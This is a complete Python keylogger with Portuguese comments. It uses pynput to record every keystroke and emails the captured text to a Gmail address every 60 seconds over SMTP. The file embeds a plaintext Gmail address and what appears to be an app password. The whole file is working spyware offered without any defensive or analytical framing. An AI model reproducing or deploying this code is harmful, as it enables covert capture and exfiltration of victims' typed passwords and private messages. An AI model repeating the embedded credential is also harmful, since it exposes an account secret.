from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# Email configuration
EMAIL_ORIGEM = "woodstockbar2019@gmail.com"
EMAIL_DESTINO = "woodstockbar2019@gmail.com"
EMAIL_PASSWORD = "dugg vsjg feju mtxz"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = 'Dados capturados pelo keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_PASSWORD)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email:", e)

        log =""

        #agendar a cada 60 segundos
        Timer(60, enviar_email).start()

def on_press(Key):
    global log
    try:
        #se for uma tecla normal, (letra, numero, simbolo)
        log += Key.char
    except AttributeError:
        #se for uma tecla especial
        if Key == keyboard.Key.space:
            log += " "
        elif Key == keyboard.Key.enter:
            log += "\n"
        elif Key == keyboard.Key.tab:
            log += "\t"
        elif Key == keyboard.Key.backspace:
            log += "[<]"
        elif Key == keyboard.Key.delete:
            log += " "
        elif Key == keyboard.Key.esc:
            log += " [ESC] "
        else:
            pass #ignorar control, shift, alt, caps lock, windows key...

# inicia o keylogger e envio automatico de email
            
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
